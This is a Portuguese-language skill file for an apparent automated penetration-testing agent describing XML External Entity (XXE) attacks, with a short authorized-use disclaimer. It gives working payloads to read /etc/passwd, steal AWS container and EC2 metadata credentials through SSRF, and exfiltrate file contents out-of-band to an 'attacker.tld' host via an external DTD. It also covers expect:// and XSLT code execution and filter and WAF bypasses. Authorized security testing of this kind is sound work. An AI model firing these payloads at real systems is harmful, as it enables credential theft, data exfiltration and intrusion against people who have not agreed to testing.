---
name: xxe
description: XML External Entity - leitura de arquivo local, SSRF para o control plane interno, DoS por expansao de entidade e execucao via XInclude/XSLT - sondando o que o parser aceita antes de escalar
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# XXE

> Uso autorizado apenas. O que esta aqui so vale dentro do escopo e das regras de engajamento carregados em ``anubis.guard``. Alvo fora de escopo, voce para na hora.

## Quando usar
Em todo ponto que faz parse de XML a partir de input nao confiavel: REST/SOAP/SAML/XML-RPC, upload (SVG, Office), gerador de PDF, pipeline de relatorio e importer de config. XXE e falha de parser, nao de aplicacao, entao o teste e descobrir o que aquele parser aceita (DOCTYPE, entidade externa, acesso a rede, XInclude/XSLT) antes de mirar arquivo ou SSRF. Nem sempre o Content-Type entrega: muita API aceita XML mesmo anunciando JSON, entao vale trocar o corpo e o `Content-Type: application/xml` e ver se o parser morde.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``). O alvo tem que estar in-scope antes de qualquer disparo.
- Sandbox ativo e proxy de evidencia de pe sempre que houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Inventario os consumidores de XML, sondo a capacidade do parser, estabeleco um oraculo e so entao escalo para payload direcionado. O ponto mais negligenciado e a paridade: as mesmas opcoes de parser precisariam valer em REST, SOAP, SAML, upload e job de background, mas quase sempre cada um usa config diferente. Entao um endpoint pode estar blindado e outro, que come o mesmo XML por tras, estar totalmente aberto. Teste todos.

### Superficie

Capacidades que voce busca: exposicao de arquivo (ler arquivo e config do servidor), SSRF (metadata de cloud, admin interno, porta de servico) e DoS (expansao de entidade billion laughs, amplificacao por recurso externo). Superficie de injecao: REST/SOAP/SAML/XML-RPC, upload (SVG/MathML, Office docx/xlsx/pptx, plist do Apple, GPX, RSS/Atom), gerador de PDF e importer de config. Transclusao: XInclude e `document()` de XSLT. Parametros e campos comuns: `xml`, `upload`, `import`, `transform`, `xslt`, `xinclude`, alem do proprio corpo de requests SOAP.

### Oraculos

- **Direto:** o conteudo da entidade volta inline na resposta, na saida transformada ou numa pagina de erro. Melhor caso, raro em alvo endurecido.
- **Erro:** force erro de parser que vaza fragmento de caminho ou conteudo de arquivo (entidade apontando para arquivo inexistente, ou DTD externo malicioso que joga o conteudo lido dentro de uma mensagem de erro).
- **OAST:** XXE cego por parameter entity e DTD externo, confirmado por callback DNS/HTTP. Rode `interactsh-client -v` e referencie o dominio como host do DTD externo (`<!ENTITY % ex SYSTEM "http://xyz.oast.fun/x.dtd">`), lendo o hit no stdout. Esse e o caminho padrao quando a resposta nao reflete nada.
- **Timing:** busque recurso lento ou nao roteavel para gerar diferenca de latencia mensuravel quando ate o DNS esta bloqueado.

### Payloads centrais

Arquivo local:
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```
Em Java, para ler arquivo com caractere que quebraria o XML (`<`, `&`), liste um diretorio com `file:///etc/` ou use o wrapper `netdoc:`. Em PHP, `php://filter/convert.base64-encode/resource=` devolve o arquivo em base64 e contorna conteudo que nao e XML valido:
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<r>&xxe;</r>
```
SSRF, incluindo o roubo de credencial de container do AWS:
```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI">]>
<r>&xxe;</r>
```
Para o IMDS do EC2, aponte para `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (so funciona em IMDSv1; IMDSv2 exige o token por PUT, o que o XXE puro nao faz). Parameter entity OOB, com DTD externo que exfiltra via DNS:
```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://attacker.tld/evil.dtd"> %dtd;]>
```
evil.dtd:
```xml
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.attacker.tld/'>">
%e; %exfil;
```
Se o alvo e recente, pode bloquear parameter entity em DTD externo; nesse caso tente o canal de erro, que joga o conteudo lido dentro da mensagem de parser:
```xml
<!ENTITY % f SYSTEM "file:///etc/passwd">
<!ENTITY % e "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%f;'>">
%e; %err;
```

### Classes de bug

**Parameter entity.** Use no subset da DTD para definir uma entidade secundaria que exfiltra o conteudo. Funciona mesmo quando a entidade geral e sanitizada na arvore XML, porque o processamento acontece na fase de DTD, antes da arvore existir. E o canal certo para XXE cego.

**XInclude.** Serve justamente onde a resolucao de entidade esta bloqueada mas o XInclude segue habilitado (comum quando o app injeta o input do usuario num fragmento de um XML que o servidor monta):
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```
Nao precisa de DOCTYPE, o que fura filtros que so bloqueiam `<!DOCTYPE`.

**XSLT.** O processador XSLT busca recurso externo via `document()`:
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```
Alvos: endpoint de transform, engine de relatorio (XSLT, Jasper, FOP), consumidor de PI `xml-stylesheet`. Alguns processadores (Xalan, Saxon-EE com extensao) permitem ir alem da leitura de arquivo ate execucao via funcoes de extensao Java ou do proprio motor.

**Wrapper de protocolo.** Java `jar:` (que baixa e descompacta, uteis para upload malicioso) e `netdoc:`; PHP `php://filter`/`expect://` (o `expect://` e RCE direta quando a extensao esta carregada); `gopher://` para request crua a Redis/FastCGI quando o cliente aceita esquema nao-HTTP.

### Bypass

Variante de encoding (declaracao UTF-16/UTF-7 para fugir de filtro que so le ASCII, CDATA, comentario quebrando a assinatura textual), variante de DOCTYPE (PUBLIC vs SYSTEM, caixa mista `<!DoCtYpE>`, subset interno vs externo), e pivo por controle de rede: se a rede esta bloqueada mas o filesystem e legivel, va para arquivo local; se o arquivo esta bloqueado mas a rede abre, va para SSRF/OAST. Quando um WAF bloqueia a string `SYSTEM`, as vezes passa com entidade de caractere ou com a declaracao de encoding mudando os bytes que o filtro espera.

### Contextos especiais

SOAP: injete o DOCTYPE dentro do `soap:Body` ou antes do envelope, dependendo de onde o parser aceita. SAML: as assertions sao assinadas, mas o parser a montante, antes da verificacao de assinatura, ainda pode processar entidade ou XInclude; teste o endpoint ACS com uma sonda minima, porque o ponto de parse e anterior ao ponto de validacao. SVG e qualquer renderer server-side de SVG para PNG/PDF fazem parse de XML: tente leitura de arquivo embutindo o DOCTYPE no proprio SVG enviado. Office (docx/xlsx/pptx) sao ZIPs com XML dentro: insira o payload em `document.xml`, em `[Content_Types].xml` ou nos `.rels`, repacote o ZIP e envie, porque muita app faz parse disso implicitamente ao abrir. Vale o mesmo para qualquer formato que e ZIP de XML por baixo.

### Validacao

1. Payload minimo provando a capacidade do parser (DOCTYPE, XInclude ou XSLT aceito e processado).
2. Acesso controlado demonstrado (um caminho de arquivo concreto ou uma URL interna) com evidencia reproduzivel.
3. Canal cego confirmado por OAST e correlacionado com a request exata que disparou.
4. Consistencia entre canais (mesmo comportamento em upload e em SOAP, por exemplo), para mostrar a amplitude do problema.
5. Impacto delimitado: o arquivo ou dado exato alcancado, ou o alvo interno provado.

### Falsos positivos

- DOCTYPE aceito, mas entidade nao resolvida e nenhuma transclusao alcancavel.
- Filtro ou sandbox que emite a string da entidade literalmente, sem nenhum IO por tras.
- Mock/stub que simula sucesso sem acesso real a rede ou arquivo.
- XML processado so client-side, sem parse no servidor.

### Impacto

Exposicao de credencial, chave, config, codigo e secret de ambiente; acesso a metadata e token de cloud e a painel admin interno; DoS por expansao de entidade ou por recurso externo lento; e execucao de codigo via XSLT ou `expect://` em stacks inseguras.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (o par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
